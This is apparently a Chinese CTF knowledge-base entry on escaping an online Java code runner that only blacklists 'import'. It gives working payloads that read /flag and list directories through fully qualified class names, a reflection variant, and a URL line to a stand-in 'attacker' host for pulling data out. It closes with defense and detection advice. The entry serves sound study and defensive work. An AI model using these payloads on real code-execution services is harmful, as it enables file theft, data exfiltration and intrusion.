---
id: ctf-web-java-runner-import-ban-fqcn-file-read
title: Java 在线代码执行器只禁 import 关键字：全限定类名直接实例化 JDK 类实现任意文件读取与网络外连
type: scenario
domain: ctf
path: ctf/web
technique: java-runner-import-blacklist-fqcn-bypass
tags:
- ctf
- java
- sandbox
- filter-bypass
- file-read
- fqcn
- import
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1147
  verified_at: '2026-12-13T11:06:02+08:00'
  notes: 已对照原文全文与2张截图核对：禁import后全限定名实例化JDK类读文件成立；原文未展示最终回显，网络外连与反射写法为等价推导，confidence medium 合理
url: /docs/ctf/web/ctf-web-java-runner-import-ban-fqcn-file-read/
draft: false
kb_aliases:
- 禁 import 绕过
- 全限定类名 java.io.BufferedReader
- Java 代码沙箱关键字过滤
- 在线运行 Java 读文件
- 源码黑名单 import
---

## 一句话结论

当在线 Java 代码执行环境用源码关键字黑名单（如禁止 `import`、禁止出现某些包名）来限制提交的代码时，限制是无效的：Java 允许在任何位置用全限定类名直接引用类，`new java.io.BufferedReader(new java.io.FileReader(path))`、`new java.net.URL(...).openStream()` 无需任何 import 即可读写文件、发起网络请求，黑名单只过滤了语法糖而非可访问的类。

## 原理

- **import 只是编译期的名字简写**：`import java.io.FileReader;` 仅把简单名绑定到全限定名，不引入任何新的可见性；不写 import 时，`java.io.FileReader` 这样的全限定名照样可以出现在任意表达式中，编译器按包路径解析。因此禁用 `import` 关键字不会减少可用的 JDK API。
- **源码文本黑名单与语言语义脱节**：过滤器若只删/拒 `import` 或匹配 `java.io` 等子串，可以用全限定名、反射（`Class.forName("java.io.FileReader")`）、`java.nio.file.Files.readAllBytes` 等大量等价写法绕过；同一类还可以通过 `javax.script`、`ProcessBuilder` 等不同入口触达。
- **为什么危害是任意文件读取/外连**：执行器本身在 JVM 进程内运行用户代码，权限即服务进程权限；`FileReader`/`Files.readAllBytes` 能读任意可读路径（如 /flag、配置文件、源码），`java.net.URL.openStream`/`Socket` 能访问内网或外带数据。执行结果通常通过标准输出回显给用户，形成完整的数据读取通道。
- 根因：把「禁止某些 API」实现为字符串过滤，而该语言天然支持多种等价引用方式（全限定名、反射、动态加载）；真正的隔离只能靠 JVM 沙箱/进程隔离/文件系统权限。

## 触发条件

- Web 应用提供在线编译/运行用户提交 Java 源码的功能（练习平台、代码评测、低代码节点等）。
- 限制手段是源码关键字或子串黑名单（如禁 `import`、禁 `Runtime`、禁 `java.io`），没有真正的 JVM SecurityManager、独立低权限进程或容器级文件隔离。
- 执行结果（stdout/stderr）会返回给提交者。
- 运行进程对目标文件（flag、配置、密钥）可读，或所在网络存在可达的内网服务。

## 利用步骤

1. 确认执行器对源码的过滤规则：提交含 `import` 的代码观察拒绝信息，再提交不含 import 但使用全限定名的等价代码。
2. 直接读取文件：
   ```java
   java.io.BufferedReader r = new java.io.BufferedReader(new java.io.FileReader("/flag"));
   String line;
   while ((line = r.readLine()) != null) { System.out.println(line); }
   r.close();
   ```
3. 若 `java.io` 子串也被拦，改用反射或 NIO：
   ```java
   Class<?> c = Class.forName("java.nio.file.Files");
   System.out.println(new String((byte[]) c.getMethod("readAllBytes", Class.forName("java.nio.file.Path")).invoke(null, Class.forName("java.nio.file.Paths").getMethod("get", String.class, String[].class).invoke(null, "/flag", new String[]{}))));
   ```
4. 需要把数据带出或探测内网时，用全限定名发起网络请求：
   ```java
   java.io.InputStream in = new java.net.URL("http://attacker/").openStream();
   ```
5. 根据回显逐步定位 flag 路径（先列目录：`new java.io.File("/").list()`）。

## PoC

```java
// 无 import 的任意文件读取
try {
    java.io.BufferedReader reader = new java.io.BufferedReader(new java.io.FileReader("/flag"));
    String line;
    while ((line = reader.readLine()) != null) { System.out.println(line); }
    reader.close();
} catch (java.io.IOException e) { e.printStackTrace(); }
```

```java
// 无 import 的目录枚举
for (String f : new java.io.File("/").list()) { System.out.println(f); }
```

说明：原文仅演示了文件读取代码，未展示最终回显；反射/NIO 变体为等价的按语言语义推导写法，需按目标过滤规则调整。

## 变体与关联

- 变体（引用方式）：全限定名、`Class.forName` + 反射、`MethodHandles`、`java.nio.file.Files`、`javax.script.ScriptEngine` 加载其它语言脚本。
- 变体（执行链）：文件读取外，可用 `java.lang.Runtime.getRuntime().exec(...)`（同样无需 import）或 `ProcessBuilder` 执行命令；远程下载 so/JAR 走 JNI/动态加载属于更重路线，需额外落地与加载条件。
- 关联：[[binary-pwn-sandbox-escape-java-setsecuritymanager-null-disable]]（真正 JVM 沙箱的关闭手法）；[[binary-pwn-sandbox-escape-processbuilder-checkexec-reflection-skip]]（命令检查点被反射绕过）。
- 边界：若执行器在独立低权限容器中运行且目标文件不可读，读取失败；若做了源码 AST 校验并禁止全限定名/反射，需寻找其它入口；执行结果不回显时只能盲打。

## 检测与防御

- 防御：不要用关键字黑名单约束代码行为——Java 的引用方式太多；确需运行不可信代码时使用独立低权限进程/容器、只读最小文件系统、禁用网络，并限制 CPU/内存/时长。
- 防御：若必须做源码审查，用 AST 解析并对类型引用做白名单（只允许业务需要的类），同时禁止反射与动态加载；但这仍不是安全边界。
- 检测：提交源码中出现全限定名（`java.io.`、`java.nio.`、`java.net.`、`java.lang.reflect`）、`Class.forName`、`Runtime`、`ProcessBuilder`；执行器进程出现异常文件打开或外连。
